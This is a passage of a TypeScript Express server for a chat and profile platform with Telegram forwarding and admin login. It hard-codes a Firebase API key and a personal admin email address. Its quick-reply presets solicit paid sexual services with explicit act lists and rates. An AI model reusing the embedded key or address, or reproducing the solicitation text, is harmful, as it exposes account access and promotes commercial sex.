import express from 'express';
import fs from 'fs';
import path from 'path';
import crypto from 'crypto';
import dns from 'dns/promises';
import net from 'net';
import {
  detectAndTranslateToEnglish,
  getLanguageDisplayName,
  hasGeminiTranslationConfigured,
  normalizeLangCode,
  translateFromEnglishToLanguage,
  translateUiStringsBatch,
} from '../server/translation.ts';

const DATA_DIR = path.resolve('/tmp', '.data');
const STORE_PATH = path.join(DATA_DIR, 'grinnnnn-db.json');
const TELEGRAM_CONFIG_PATH = path.join(DATA_DIR, 'telegram-config.json');
const SHARED_REDIS_KEY = 'grinnnnn:shared:v1';
const DEFAULT_FIREBASE_PROJECT_ID = 'project-637b0a67-8b7c-4310-900';
const DEFAULT_FIREBASE_DB_ID = 'ai-studio-3ce05180-b546-4939-a018-357051c96036';
const DEFAULT_FIREBASE_API_KEY = 'AIzaSyC2JtKgSIatModQ13rXNxtLqxxLTqCCIhw';

function isPrivateOrDisallowedIp(ip: string): boolean {
  const clean = ip.trim().toLowerCase().replace(/^\[|\]$/g, '');
  if (!clean) return true;
  if (clean.startsWith('::ffff:')) {
    return isPrivateOrDisallowedIp(clean.slice(7));
  }
  if (net.isIPv4(clean)) {
    const parts = clean.split('.').map(Number);
    if (parts.length !== 4 || parts.some((n) => Number.isNaN(n))) return true;
    const [a, b] = parts;
    if (a === 0 || a === 10 || a === 127) return true;
    if (a === 169 && b === 254) return true;
    if (a === 172 && b >= 16 && b <= 31) return true;
    if (a === 192 && b === 168) return true;
    if (a === 100 && b >= 64 && b <= 127) return true;
    if (a >= 224) return true;
    return false;
  }
  if (net.isIPv6(clean)) {
    if (clean === '::' || clean === '::1') return true;
    if (clean.startsWith('fe80:') || clean.startsWith('fc') || clean.startsWith('fd')) return true;
    return false;
  }
  return true;
}

async function assertSafeExternalUrl(rawUrl: string): Promise<URL | null> {
  try {
    const parsed = new URL(rawUrl);
    if (parsed.protocol !== 'https:' && parsed.protocol !== 'http:') return null;
    if (parsed.username || parsed.password) return null;
    const host = parsed.hostname.toLowerCase();
    if (
      !host ||
      host === 'localhost' ||
      host.endsWith('.localhost') ||
      host.endsWith('.local') ||
      host.endsWith('.internal')
    ) {
      return null;
    }
    if (net.isIP(host)) {
      return isPrivateOrDisallowedIp(host) ? null : parsed;
    }
    const resolved = await dns.lookup(host, { all: true });
    if (!resolved || resolved.length === 0) return null;
    if (resolved.some((entry) => isPrivateOrDisallowedIp(entry.address))) return null;
    return parsed;
  } catch {
    return null;
  }
}

function isSafeTelegramFilePath(filePath: string | undefined): filePath is string {
  if (!filePath || typeof filePath !== 'string') return false;
  if (filePath.includes('..') || path.isAbsolute(filePath) || filePath.includes('\\')) return false;
  return /^[a-zA-Z0-9_.\-/]{1,300}$/.test(filePath);
}

interface TelegramQuickPreset {
  id: string;
  label: string;
  message: string;
  includePhoto?: boolean;
  isExpiring?: boolean;
}

const DEFAULT_AUTO_WELCOME_ENABLED = false;

const DEFAULT_AUTO_WELCOME_MESSAGE =
  'Hey! Thanks for reaching out to {name} 😊 how may I serve you?';

const DEFAULT_TELEGRAM_QUICK_PRESETS: TelegramQuickPreset[] = [
  {
    id: 'welcome',
    label: '👋 Welcome Reply',
    message: DEFAULT_AUTO_WELCOME_MESSAGE,
  },
  {
    id: 'available',
    label: '✅ Available Now',
    message: 'Hey handsome! how can i serve you ?',
  },
  {
    id: 'rates',
    label: '💎 Rates',
    message:
      '30mins  (120$)\n1hr (220$)\n1hr 30mins (320$)\n2hrs (420$)\n2hrs30mins (420$)\n3hrs (500$)\nOvernight (800$)',
  },
  {
    id: 'incall',
    label: '📍services norm',
    message:
      "🔥 **YOUR PLEASURE, YOUR FANTASY, YOUR EXPERIENCE!** 🔥\n\nLooking for an unforgettable experience filled with passion, intimacy, and excitement? I'm here to make your time truly special. 💋\n\n✨ **SERVICES & EXPERIENCES**\n- Incall & Outcall\n- Car Calls\n- Sensual 69\n- Cowgirl & Reverse Cowgirl\n- Doggy Style\n- Erotic Body-to-Body Experience\n- Sensual Massage & GFE\n- Passionate Kissing\n- Oral Pleasure (BJ)\n- Intimate, adventurous experiences tailored to your desires.\n\n💕 **YOUR COMFORT IS MY PRIORITY!**\n\nI'm 100.1% committed to making you feel comfortable, appreciated, and relaxed. I'm polite, loving, caring, affectionate, and know how to create an atmosphere filled with chemistry and excitement.\n\nExpect sweetness, confidence, great energy, and an experience worth remembering.\n\n**Come as a stranger, leave with a beautiful memory.** 😘",
  },
  {
    id: 'insession',
    label: '⏳ In Session',
    message:
      "Hey babe, I'm wrapping up a session right now — I'll be free in about 30 mins. Should I hold a spot for you?",
  },
  {
    id: 'photo',
    label: '📸 Send Pic + Hi',
    message: "Hey 😉 Here's a fresh photo from {name}. Let me know when you're free to connect.",
    includePhoto: true,
  },
  {
    id: 'custom_4xzfo',
    label: 'massage services',
    message:
      "🔥 **INDULGE IN PLEASURE, PASSION & TOTAL RELAXATION!** 🔥\n\nReady for an extraordinary experience that awakens your senses and leaves you wanting more? Step into a world of sensual indulgence, relaxation, and unforgettable moments. 💋\n\n### 💋 Intimate Experiences\nAvailable for **Incall, Outcall & Car Call Services.**\n\nEnjoy a variety of intimate experiences, including:\n\n- Anal Play\n- Cowgirl & Reverse Cowgirl\n- Doggy Style\n- 69 & Mutual Pleasure\n- Sensual Rides\n- BDSM & Erotic Experiences\n- Passionate Kissing & Intimate Touch\n- Girlfriend Experience (GFE)\n- Personalized Experiences Tailored to Your Desires\n\n### 🌹 Massage & Body Treatments\n\nRelax, unwind, and let your stress melt away with a selection of massage experiences:\n\n- **Swedish Massage** – Gentle relaxation and stress relief.\n- **Hot Stone Massage** – Warm stones to soothe tired muscles.\n- **Thai Massage** – Stretching and traditional bodywork.\n- **Reiki Energy Healing** – A calming, restorative experience.\n- **Erotic Massage** – Sensual relaxation and intimate indulgence.\n- **Nuru Massage** – A luxurious, full-body sensual massage.\n\n### ❤️ YOUR COMFORT, MY PRIORITY!\n\nExpect warmth, discretion, genuine hospitality, a caring touch, and a truly unforgettable experience tailored to your desires. 😘",
  },
];

const LEGACY_AVAILABLE_MSG_NORMALIZED =
  'Hey handsome! how can i serve you ? When were you hoping to meet?';

function ensureWelcomePresetInList(
  presets: TelegramQuickPreset[],
  welcomeMessage?: string
): TelegramQuickPreset[] {
  const normalized = normalizeQuickPresets(presets);
  const cleanedWelcome = (welcomeMessage || '').trim() || DEFAULT_AUTO_WELCOME_MESSAGE;
  const hasWelcome = normalized.some(
    (p) =>
      p.id === 'welcome' ||
      p.label.toLowerCase().includes('welcome reply') ||
      p.message.trim() === cleanedWelcome
  );
  if (hasWelcome) return normalized;
  if (normalized.length >= 12) return normalized;
  return [
    {
      id: 'welcome',
      label: '👋 Welcome Reply',
      message: cleanedWelcome,
    },
    ...normalized,
  ].slice(0, 12);
}

function normalizeQuickPresets(raw: unknown): TelegramQuickPreset[] {
  if (!Array.isArray(raw)) return DEFAULT_TELEGRAM_QUICK_PRESETS.map((p) => ({ ...p }));
  const cleaned: TelegramQuickPreset[] = [];
  const seenIds = new Set<string>();
  for (let i = 0; i < raw.length && cleaned.length < 12; i++) {
    const item = raw[i] as Partial<TelegramQuickPreset> | null;
    if (!item || typeof item !== 'object') continue;
    const label = String(item.label || '').trim().slice(0, 32);
    let message = String(item.message || '').trim().slice(0, 3800);
    if (!label || (!message && !item.includePhoto)) continue;
    let id = String(item.id || `p_${i + 1}`)
      .replace(/[^a-zA-Z0-9_\-]/g, '')
      .slice(0, 20);
    if (!id || seenIds.has(id)) {
      id = `p_${i + 1}_${cleaned.length}`;
    }
    if (id === 'available' && message.replace(/\s+/g, ' ').trim() === LEGACY_AVAILABLE_MSG_NORMALIZED) {
      message = 'Hey handsome! how can i serve you ?';
    }
    seenIds.add(id);
    cleaned.push({
      id,
      label,
      message,
      includePhoto: Boolean(item.includePhoto),
      isExpiring: Boolean(item.isExpiring),
    });
  }
  return cleaned.length > 0 ? cleaned : DEFAULT_TELEGRAM_QUICK_PRESETS.map((p) => ({ ...p }));
}

interface TelegramConfig {
  botToken: string;
  adminChatId: string;
  enabled: boolean;
  forwardMessages: boolean;
  forwardSignIns: boolean;
  forwardReports: boolean;
  botUsername?: string;
  quickPresets?: TelegramQuickPreset[];
  autoWelcomeEnabled?: boolean;
  autoWelcomeMessage?: string;
  autoWelcomeMovedToShortcutV1?: boolean;
}

interface TelegramThreadMapping {
  conversationId: string;
  visitorId: string;
  visitorLabel: string;
  profileId: string;
  providerName: string;
  createdAt: number;
  sentMessageId?: string;
}

interface TelegramReplyPayload {
  text?: string;
  mediaType?: 'image' | 'video' | 'audio' | 'location';
  imageUrl?: string;
  videoUrl?: string;
  videoDuration?: string;
  isExpiring?: boolean;
  viewOnceSeconds?: number;
  isAudio?: boolean;
  audioUrl?: string;
  audioDuration?: string;
  isLocation?: boolean;
  locationName?: string;
  originalText?: string;
  detectedLanguage?: string;
  detectedLanguageName?: string;
  translatedTextEn?: string;
  translatedLang?: string;
  translatedLangName?: string;
}

interface DetectedTelegramChat {
  chatId: string;
  title: string;
  username?: string;
  lastSeenAt: number;
}

interface StoredMessage {
  id: string;
  senderId: string;
  visitorId?: string;
  text?: string;
  originalText?: string;
  detectedLanguage?: string;
  detectedLanguageName?: string;
  translatedTextEn?: string;
  translatedLang?: string;
  translatedLangName?: string;
  tapType?: string;
  mediaType?: string;
  imageUrl?: string;
  videoUrl?: string;
  videoDuration?: string;
  thumbnailUrl?: string;
  isExpiring?: boolean;
  isExpired?: boolean;
  viewOnceSeconds?: number;
  isAudio?: boolean;
  audioUrl?: string;
  audioDuration?: string;
  isLocation?: boolean;
  locationName?: string;
  timestamp: string;
  createdAt?: number;
  editedAt?: number;
  read: boolean;
  readAt?: string;
  readByAdmin?: boolean;
  deliveryStatus?: string;
}

interface StoredConversation {
  conversationId: string;
  visitorId: string;
  visitorLabel: string;
  visitorLanguage?: string;
  visitorLanguageName?: string;
  profileId: string;
  unreadCount: number;
  adminUnreadCount: number;
  leadStage?: string;
  adminNotes?: string;
  updatedAt?: number;
  deletedMessageIds?: string[];
  lastMessage: StoredMessage;
  messages: StoredMessage[];
}

interface StoredReview {
  id: string;
  profileId: string;
  authorName: string;
  rating: number;
  comment: string;
  dateFormatted: string;
  createdAt: number;
  isVerified?: boolean;
  tag?: string;
}

interface StoredState {
  conversations: Record<string, StoredConversation>;
  signInRecords: Array<Record<string, unknown>>;
  reports: Array<Record<string, unknown>>;
  providerStatuses: Record<string, string>;
  profiles: Array<Record<string, unknown>>;
  deletedProfileIds?: string[];
  deletedProfileTimestamps?: Record<string, number>;
  profileReviews?: Record<string, StoredReview[]>;
  telegramMessageMap?: Record<string, TelegramThreadMapping>;
  pinnedTelegramThread?: TelegramThreadMapping | null;
  lastForwardedTelegramThread?: TelegramThreadMapping | null;
  lastListedTelegramThreads?: TelegramThreadMapping[];
  pendingTelegramMedia?: { payload: TelegramReplyPayload; createdAt: number } | null;
  detectedTelegramChats?: DetectedTelegramChat[];
  telegramQuickPresets?: TelegramQuickPreset[];
  autoWelcomeEnabled?: boolean;
  autoWelcomeMessage?: string;
  autoWelcomeMovedToShortcutV1?: boolean;
  telegramPresetsUpdatedAt?: number;
  telegramConfig?: TelegramConfig;
  telegramConfigUpdatedAt?: number;
  telegramForwardedMessageIds?: string[];
  adminPasscodeHash?: string;
  adminTokenSecret?: string;
}

function ensureDir() {
  try {
    if (!fs.existsSync(DATA_DIR)) {
      fs.mkdirSync(DATA_DIR, { recursive: true });
    }
  } catch {
    // ignore
  }
}

function loadState(): StoredState {
  try {
    ensureDir();
    if (fs.existsSync(STORE_PATH)) {
      const parsed = JSON.parse(fs.readFileSync(STORE_PATH, 'utf-8'));
      return {
        conversations: parsed.conversations || {},
        signInRecords: Array.isArray(parsed.signInRecords) ? parsed.signInRecords : [],
        reports: Array.isArray(parsed.reports) ? parsed.reports : [],
        providerStatuses: parsed.providerStatuses || {},
        profiles: Array.isArray(parsed.profiles) ? parsed.profiles : [],
        deletedProfileIds: Array.isArray(parsed.deletedProfileIds) ? parsed.deletedProfileIds : [],
        deletedProfileTimestamps:
          parsed.deletedProfileTimestamps && typeof parsed.deletedProfileTimestamps === 'object'
            ? parsed.deletedProfileTimestamps
            : {},
        profileReviews:
          parsed.profileReviews && typeof parsed.profileReviews === 'object'
            ? parsed.profileReviews
            : {},
        telegramMessageMap:
          parsed.telegramMessageMap && typeof parsed.telegramMessageMap === 'object'
            ? parsed.telegramMessageMap
            : {},
        pinnedTelegramThread: parsed.pinnedTelegramThread || null,
        lastForwardedTelegramThread: parsed.lastForwardedTelegramThread || null,
        lastListedTelegramThreads: Array.isArray(parsed.lastListedTelegramThreads)
          ? parsed.lastListedTelegramThreads
          : [],
        pendingTelegramMedia: parsed.pendingTelegramMedia || null,
        detectedTelegramChats: Array.isArray(parsed.detectedTelegramChats)
          ? parsed.detectedTelegramChats
          : [],
        telegramQuickPresets: Array.isArray(parsed.telegramQuickPresets)
          ? normalizeQuickPresets(parsed.telegramQuickPresets)
          : undefined,
        autoWelcomeEnabled:
          typeof parsed.autoWelcomeEnabled === 'boolean' ? parsed.autoWelcomeEnabled : undefined,
        autoWelcomeMessage:
          typeof parsed.autoWelcomeMessage === 'string' ? parsed.autoWelcomeMessage : undefined,
        autoWelcomeMovedToShortcutV1:
          typeof parsed.autoWelcomeMovedToShortcutV1 === 'boolean'
            ? parsed.autoWelcomeMovedToShortcutV1
            : undefined,
        telegramPresetsUpdatedAt:
          typeof parsed.telegramPresetsUpdatedAt === 'number'
            ? parsed.telegramPresetsUpdatedAt
            : undefined,
        telegramConfig:
          parsed.telegramConfig && typeof parsed.telegramConfig === 'object'
            ? (parsed.telegramConfig as TelegramConfig)
            : undefined,
        telegramConfigUpdatedAt:
          typeof parsed.telegramConfigUpdatedAt === 'number'
            ? parsed.telegramConfigUpdatedAt
            : undefined,
        telegramForwardedMessageIds: Array.isArray(parsed.telegramForwardedMessageIds)
          ? parsed.telegramForwardedMessageIds.filter((id: unknown): id is string => typeof id === 'string').slice(-500)
          : [],
        adminPasscodeHash: typeof parsed.adminPasscodeHash === 'string' ? parsed.adminPasscodeHash : '',
        adminTokenSecret: typeof parsed.adminTokenSecret === 'string' ? parsed.adminTokenSecret : '',
      };
    }
  } catch {
    // fallback
  }
  return {
    conversations: {},
    signInRecords: [],
    reports: [],
    providerStatuses: {},
    profiles: [],
    deletedProfileIds: [],
    deletedProfileTimestamps: {},
    profileReviews: {},
    telegramMessageMap: {},
    pinnedTelegramThread: null,
    lastListedTelegramThreads: [],
    pendingTelegramMedia: null,
    detectedTelegramChats: [],
    adminPasscodeHash: '',
    adminTokenSecret: '',
  };
}

let state: StoredState = loadState();
let stateDirtyForRemote = false;

function saveState() {
  stateDirtyForRemote = true;
  try {
    ensureDir();
    fs.writeFileSync(STORE_PATH, JSON.stringify(state));
  } catch {
    // ignore
  }
}

function getAdminTokenSecret(): string {
  const envSecret = (process.env.ADMIN_TOKEN_SECRET || '').trim();
  if (envSecret) return envSecret;
  if (state.adminTokenSecret && state.adminTokenSecret.length >= 32) {
    return state.adminTokenSecret;
  }
  const envPass = (process.env.ADMIN_PASSCODE || '').trim();
  const botTok = getEnvTelegramToken();
  if (envPass || botTok) {
    return crypto
      .createHash('sha256')
      .update(`admin_token:${envPass}:${botTok}:${DEFAULT_FIREBASE_PROJECT_ID}`)
      .digest('hex');
  }
  const generated = crypto.randomBytes(32).toString('hex');
  state.adminTokenSecret = generated;
  saveState();
  return generated;
}

function hashPasscode(passcode: string): string {
  const salt = crypto.randomBytes(16).toString('hex');
  const derived = crypto.scryptSync(passcode, salt, 64).toString('hex');
  return `${salt}:${derived}`;
}

function verifyPasscodeHash(passcode: string, stored: string): boolean {
  const parts = stored.split(':');
  if (parts.length !== 2) return false;
  const [salt, hexHash] = parts;
  if (!salt || !hexHash) return false;
  try {
    const derived = crypto.scryptSync(passcode, salt, 64);
    const expected = Buffer.from(hexHash, 'hex');
    if (derived.length !== expected.length) return false;
    return crypto.timingSafeEqual(derived, expected);
  } catch {
    return false;
  }
}

function isAdminPasscodeConfigured(): boolean {
  return Boolean((process.env.ADMIN_PASSCODE || '').trim() || state.adminPasscodeHash);
}

function verifyAdminPasscode(input: string): boolean {
  if (!input || typeof input !== 'string') return false;
  const cleanInput = input.trim();
  if (!cleanInput) return false;

  if (state.adminPasscodeHash && verifyPasscodeHash(cleanInput, state.adminPasscodeHash)) {
    return true;
  }

  let envPass = (process.env.ADMIN_PASSCODE || '').trim();
  if (!envPass) return false;

  const matchesEnv = (candidate: string): boolean => {
    const a = crypto.createHash('sha256').update(cleanInput).digest();
    const b = crypto.createHash('sha256').update(candidate).digest();
    return crypto.timingSafeEqual(a, b);
  };

  if (matchesEnv(envPass)) return true;

  if (
    envPass.length >= 2 &&
    ((envPass.startsWith('"') && envPass.endsWith('"')) ||
      (envPass.startsWith("'") && envPass.endsWith("'")))
  ) {
    const unquoted = envPass.slice(1, -1).trim();
    if (unquoted && matchesEnv(unquoted)) return true;
  }

  return false;
}

function signAdminToken(ttlMs = 24 * 60 * 60 * 1000): string {
  const now = Date.now();
  const payload = Buffer.from(
    JSON.stringify({ role: 'admin', iat: now, exp: now + ttlMs }),
    'utf-8'
  ).toString('base64url');
  const sig = crypto
    .createHmac('sha256', getAdminTokenSecret())
    .update(payload)
    .digest('base64url');
  return `${payload}.${sig}`;
}

function verifyAdminToken(token: string | undefined): boolean {
  if (!token || typeof token !== 'string') return false;
  const dot = token.indexOf('.');
  if (dot <= 0) return false;
  const payloadB64 = token.slice(0, dot);
  const sigB64 = token.slice(dot + 1);
  if (!payloadB64 || !sigB64) return false;
  try {
    const expectedSig = crypto
      .createHmac('sha256', getAdminTokenSecret())
      .update(payloadB64)
      .digest('base64url');
    const a = Buffer.from(sigB64, 'utf-8');
    const b = Buffer.from(expectedSig, 'utf-8');
    if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) return false;
    const decoded = JSON.parse(Buffer.from(payloadB64, 'base64url').toString('utf-8')) as {
      role?: string;
      exp?: number;
    };
    return decoded?.role === 'admin' && typeof decoded.exp === 'number' && decoded.exp > Date.now();
  } catch {
    return false;
  }
}

function extractAdminTokenFromRequest(req: express.Request): string {
  const auth = req.header('authorization') || '';
  if (/^Bearer\s+/i.test(auth)) {
    return auth.replace(/^Bearer\s+/i, '').trim();
  }
  if (typeof req.query.token === 'string' && req.query.token.trim()) {
    return req.query.token.trim();
  }
  return '';
}

const ADMIN_GOOGLE_EMAIL = 'willybry99@gmail.com';
const verifiedFirebaseIdTokens = new Map<string, number>();

async function verifyFirebaseAdminIdToken(
  idToken: string | undefined
): Promise<{ ok: boolean; email?: string }> {
  const clean = typeof idToken === 'string' ? idToken.trim() : '';
  if (!clean || clean.length < 20 || clean.length > 8192) {
    return { ok: false };
  }
  const cacheKey = crypto.createHash('sha256').update(clean).digest('hex');
  const cachedExp = verifiedFirebaseIdTokens.get(cacheKey);
  if (cachedExp && cachedExp > Date.now()) {
    return { ok: true, email: ADMIN_GOOGLE_EMAIL };
  }

  const apiKey = (process.env.FIREBASE_API_KEY || '').trim() || DEFAULT_FIREBASE_API_KEY;
  if (!apiKey) return { ok: false };

  try {
    const res = await fetch(
      `https://identitytoolkit.googleapis.com/v1/accounts:lookup?key=${encodeURIComponent(apiKey)}`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ idToken: clean }),
        signal: AbortSignal.timeout(4500),
      }
    );
    if (!res.ok) return { ok: false };
    const data = (await res.json()) as {
      users?: Array<{ email?: string; emailVerified?: boolean }>;
    };
    const user = data?.users?.[0];
    const email = typeof user?.email === 'string' ? user.email.trim().toLowerCase() : '';
    if (!user?.emailVerified || email !== ADMIN_GOOGLE_EMAIL) {
      return { ok: false };
    }
    if (verifiedFirebaseIdTokens.size >= 50) {
      const oldestKey = verifiedFirebaseIdTokens.keys().next().value;
      if (oldestKey) verifiedFirebaseIdTokens.delete(oldestKey);
    }
    verifiedFirebaseIdTokens.set(cacheKey, Date.now() + 5 * 60 * 1000);
    return { ok: true, email };
  } catch {
    return { ok: false };
  }
}

function isAdminRequest(req: express.Request): boolean {
  return verifyAdminToken(extractAdminTokenFromRequest(req));
}

async function isAdminRequestAsync(req: express.Request): Promise<boolean> {
  if (isAdminRequest(req)) return true;
  const fbToken = req.header('x-firebase-id-token') || '';
  if (!fbToken) return false;
  const verified = await verifyFirebaseAdminIdToken(fbToken);
  return verified.ok;
}

async function requireAdminAuth(
  req: express.Request,
  res: express.Response,
  next: express.NextFunction
): Promise<void> {
  try {
    await hydrateSharedState(2000);
    if (!(await isAdminRequestAsync(req))) {
      res.status(401).json({ error: 'Unauthorized: admin authentication required' });
      return;
    }
    next();
  } catch (err) {
    next(err);
  }
}

function getTelegramWebhookSecret(): string {
  const explicit = (process.env.TELEGRAM_WEBHOOK_SECRET || '').trim();
  if (explicit) return explicit;
  const tok = (telegramConfig?.botToken || getEnvTelegramToken() || '').trim();
  if (!tok) return '';
  const seedKey =
    (process.env.ADMIN_TOKEN_SECRET || '').trim() ||
    (process.env.ADMIN_PASSCODE || '').trim() ||
    (process.env.FIREBASE_PROJECT_ID || '').trim() ||
    DEFAULT_FIREBASE_PROJECT_ID;
  return crypto
    .createHmac('sha256', seedKey)
    .update(`tg_webhook:${tok}`)
    .digest('base64url')
    .replace(/[^a-zA-Z0-9_-]/g, '')
    .slice(0, 48);
}

type StorageBackendType =
  | 'vercel-kv'
  | 'upstash-redis'
  | 'firestore-admin'
  | 'firestore-rest'
  | 'ephemeral-tmp';

interface ServiceAccountCreds {
  client_email: string;
  private_key: string;
  project_id?: string;
}

function getRedisRestConfig(): { url: string; token: string; backend: 'vercel-kv' | 'upstash-redis' } | null {
  const kvUrl = (process.env.KV_REST_API_URL || '').trim().replace(/\/+$/, '');
  const kvToken = (process.env.KV_REST_API_TOKEN || '').trim();
  if (kvUrl && kvToken) {
    return { url: kvUrl, token: kvToken, backend: 'vercel-kv' };
  }
  const upUrl = (process.env.UPSTASH_REDIS_REST_URL || '').trim().replace(/\/+$/, '');
  const upToken = (process.env.UPSTASH_REDIS_REST_TOKEN || '').trim();
  if (upUrl && upToken) {
    return { url: upUrl, token: upToken, backend: 'upstash-redis' };
  }
  return null;
}

function getFirebaseServiceAccount(): ServiceAccountCreds | null {
  const rawJson = (process.env.FIREBASE_SERVICE_ACCOUNT_JSON || '').trim();
  const rawB64 = (process.env.FIREBASE_SERVICE_ACCOUNT_BASE64 || '').trim();
  const candidate = rawJson || (rawB64 ? Buffer.from(rawB64, 'base64').toString('utf8') : '');
  if (!candidate) return null;
  try {
    const parsed = JSON.parse(candidate) as Partial<ServiceAccountCreds>;
    if (parsed.client_email && parsed.private_key) {
      return {
        client_email: parsed.client_email,
        private_key: parsed.private_key.replace(/\\n/g, '\n'),
        project_id: parsed.project_id,
      };
    }
  } catch {
    // ignore malformed service account JSON
  }
  return null;
}

function getStorageBackend(): StorageBackendType {
  if (getRedisRestConfig()) return getRedisRestConfig()!.backend;
  if (getFirebaseServiceAccount()) return 'firestore-admin';
  const apiKey = (process.env.FIREBASE_API_KEY || '').trim() || DEFAULT_FIREBASE_API_KEY;
  if (apiKey) return 'firestore-rest';
  return 'ephemeral-tmp';
}

let cachedGoogleToken: { token: string; expiresAt: number } | null = null;

async function getGoogleDatastoreAccessToken(sa: ServiceAccountCreds): Promise<string | null> {
  if (cachedGoogleToken && Date.now() < cachedGoogleToken.expiresAt - 60_000) {
    return cachedGoogleToken.token;
  }
  try {
    const nowSec = Math.floor(Date.now() / 1000);
    const header = Buffer.from(JSON.stringify({ alg: 'RS256', typ: 'JWT' })).toString('base64url');
    const claim = Buffer.from(
      JSON.stringify({
        iss: sa.client_email,
        scope: 'https://www.googleapis.com/auth/datastore',
        aud: 'https://oauth2.googleapis.com/token',
        iat: nowSec,
        exp: nowSec + 3600,
      })
    ).toString('base64url');
    const unsigned = `${header}.${claim}`;
    const signer = crypto.createSign('RSA-SHA256');
    signer.update(unsigned);
    signer.end();
    const signature = signer.sign(sa.private_key).toString('base64url');
    const assertion = `${unsigned}.${signature}`;

    const res = await fetch('https://oauth2.googleapis.com/token', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: `grant_type=urn%3Aietf%3Aparams%3Aoauth%3Agrant-type%3Ajwt-bearer&assertion=${encodeURIComponent(
        assertion
      )}`,
      signal: AbortSignal.timeout(4000),
    });
    if (!res.ok) return null;
    const data = (await res.json()) as { access_token?: string; expires_in?: number };
    if (!data.access_token) return null;
    cachedGoogleToken = {
      token: data.access_token,
      expiresAt: Date.now() + (data.expires_in || 3600) * 1000,
    };
    return data.access_token;
  } catch {
    return null;
  }
}

function mergeStoredStates(base: StoredState, incoming: Partial<StoredState> | null): StoredState {
  if (!incoming || typeof incoming !== 'object') return base;

  const mergedConversations: Record<string, StoredConversation> = { ...(base.conversations || {}) };
  if (incoming.conversations && typeof incoming.conversations === 'object') {
    for (const [cid, incConv] of Object.entries(incoming.conversations)) {
      if (!incConv) continue;
      const curConv = mergedConversations[cid];
      if (!curConv) {
        mergedConversations[cid] = incConv;
        continue;
      }
      const deletedIds = new Set<string>([
        ...(curConv.deletedMessageIds || []),
        ...(incConv.deletedMessageIds || []),
      ]);
      const msgMap = new Map<string, StoredMessage>();
      for (const m of curConv.messages || []) {
        if (m?.id && !deletedIds.has(m.id)) msgMap.set(m.id, m);
      }
      for (const m of incConv.messages || []) {
        if (!m?.id || deletedIds.has(m.id)) continue;
        const prev = msgMap.get(m.id);
        if (!prev) {
          msgMap.set(m.id, m);
        } else {
          const prevEditedAt = prev.editedAt || 0;
          const incEditedAt = m.editedAt || 0;
          const keepPrevText = prevEditedAt > incEditedAt;
          const mergedEditedAt = Math.max(prevEditedAt, incEditedAt) || undefined;
          msgMap.set(m.id, {
            ...prev,
            ...m,
            text: keepPrevText ? prev.text : m.text,
            editedAt: mergedEditedAt,
            read: Boolean(prev.read || m.read),
            readByAdmin: Boolean(prev.readByAdmin || m.readByAdmin),
            isExpired: Boolean(prev.isExpired || m.isExpired),
            readAt: m.readAt || prev.readAt,
            deliveryStatus:
              prev.deliveryStatus === 'read' || m.deliveryStatus === 'read'
                ? 'read'
                : m.deliveryStatus || prev.deliveryStatus,
          });
        }
      }
      const mergedMsgs = Array.from(msgMap.values()).sort(
        (a, b) => (a.createdAt || 0) - (b.createdAt || 0)
      );
      const useIncomingMeta = (incConv.updatedAt || 0) >= (curConv.updatedAt || 0);
      const fallbackLast: StoredMessage = {
        id: '0',
        senderId: 'me',
        text: '',
        timestamp: '',
        read: true,
      };
      mergedConversations[cid] = {
        ...(useIncomingMeta ? curConv : incConv),
        ...(useIncomingMeta ? incConv : curConv),
        deletedMessageIds: Array.from(deletedIds).slice(-50),
        messages: mergedMsgs,
        lastMessage: mergedMsgs[mergedMsgs.length - 1] || fallbackLast,
        updatedAt: Math.max(curConv.updatedAt || 0, incConv.updatedAt || 0),
        unreadCount: useIncomingMeta ? incConv.unreadCount : curConv.unreadCount,
        adminUnreadCount: useIncomingMeta ? incConv.adminUnreadCount : curConv.adminUnreadCount,
      };
    }
  }

  const signInMap = new Map<string, Record<string, unknown>>();
  for (const r of [...(base.signInRecords || []), ...(incoming.signInRecords || [])]) {
    if (!r || typeof r !== 'object') continue;
    const { password: _discardedPw, ...safeRec } = r;
    const id = String(safeRec?.id || '');
    if (id && !signInMap.has(id)) signInMap.set(id, safeRec);
  }

  const reportMap = new Map<string, Record<string, unknown>>();
  for (const r of [...(base.reports || []), ...(incoming.reports || [])]) {
    const id = String(r?.id || '');
    if (id) {
      const prev = reportMap.get(id);
      reportMap.set(
        id,
        prev && prev.status === 'resolved' ? { ...r, status: 'resolved' } : r
      );
    }
  }

  const tgMap: Record<string, TelegramThreadMapping> = {
    ...(base.telegramMessageMap || {}),
    ...(incoming.telegramMessageMap || {}),
  };
  const tgKeys = Object.keys(tgMap);
  if (tgKeys.length > 500) {
    tgKeys.sort((a, b) => (tgMap[a]?.createdAt || 0) - (tgMap[b]?.createdAt || 0));
    for (const k of tgKeys.slice(0, tgKeys.length - 500)) {
      delete tgMap[k];
    }
  }

  const mergedReviews: Record<string, StoredReview[]> = { ...(base.profileReviews || {}) };
  if (incoming.profileReviews && typeof incoming.profileReviews === 'object') {
    for (const [pid, list] of Object.entries(incoming.profileReviews)) {
      if (!Array.isArray(list)) continue;
      const revMap = new Map<string, StoredReview>();
      for (const r of [...(mergedReviews[pid] || []), ...list]) {
        if (r?.id && !revMap.has(r.id)) revMap.set(r.id, r);
      }
      mergedReviews[pid] = Array.from(revMap.values())
        .sort((a, b) => (b.createdAt || 0) - (a.createdAt || 0))
        .slice(0, 50);
    }
  }

  const chatMap = new Map<string, DetectedTelegramChat>();
  for (const c of [...(base.detectedTelegramChats || []), ...(incoming.detectedTelegramChats || [])]) {
    if (!c?.chatId) continue;
    const prev = chatMap.get(c.chatId);
    if (!prev || c.lastSeenAt >= prev.lastSeenAt) chatMap.set(c.chatId, c);
  }

  const deletedTimestamps: Record<string, number> = {
    ...(base.deletedProfileTimestamps || {}),
  };
  if (incoming.deletedProfileTimestamps && typeof incoming.deletedProfileTimestamps === 'object') {
    for (const [id, ts] of Object.entries(incoming.deletedProfileTimestamps)) {
      const nTs = Number(ts || 0);
      if (nTs > (deletedTimestamps[id] || 0)) {
        deletedTimestamps[id] = nTs;
      }
    }
  }
  for (const id of [...(base.deletedProfileIds || []), ...(incoming.deletedProfileIds || [])]) {
    if (id && !deletedTimestamps[id]) {
      deletedTimestamps[id] = 1;
    }
  }

  const profileMap = new Map<string, Record<string, unknown>>();
  for (const list of [base.profiles || [], incoming.profiles || []]) {
    for (const item of list) {
      const id = String(item?.id || '');
